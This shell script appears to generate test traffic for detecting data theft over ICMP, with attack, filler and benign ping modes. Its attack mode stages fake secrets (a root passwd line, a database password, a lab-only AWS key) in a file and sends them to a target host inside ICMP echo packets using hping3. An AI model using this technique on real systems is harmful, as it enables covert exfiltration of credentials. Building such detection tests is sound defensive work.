#!/bin/sh
# attack = hping3 ICMP mode reading the payload from a staged file: -1 (icmp echo) -E <file> -d 64 (data size), 30 packets.
# attack-xfill = hping3 -1 -d 64 without a file: data filled with 'X' (datahandler.c), no exfiltration (informational).
# benign = ordinary pings: iputils ping (default 56 and -s 120), BusyBox ping, Windows-pattern echo (scapy).
set -e
host="$1"; mode="${2:-attack}"
sleep 2
case "$mode" in
  attack)
    { echo "root:x:0:0:root:/root:/bin/bash"; echo "db_password=Winter2026!"; echo "AWS_SECRET_ACCESS_KEY=lab0nly0not0a0real0key0000000000"; head -c 1200 /usr/share/common-licenses/GPL-3; } > /tmp/loot.txt
    hping3 -1 -E /tmp/loot.txt -d 64 -c 30 -i u200000 "$host" || true
    ;;
  attack-xfill) hping3 -1 -d 64 -c 10 -i u200000 "$host" || true ;;
  benign)
    ping -c 4 -i 0.5 "$host"; ping -c 3 -s 120 -i 0.5 "$host"
    busybox ping -c 3 "$host"
    python3 /usr/local/bin/winping.py "$host"
    ;;
  *) echo "Error: unknown mode $mode" >&2; exit 2;;
esac
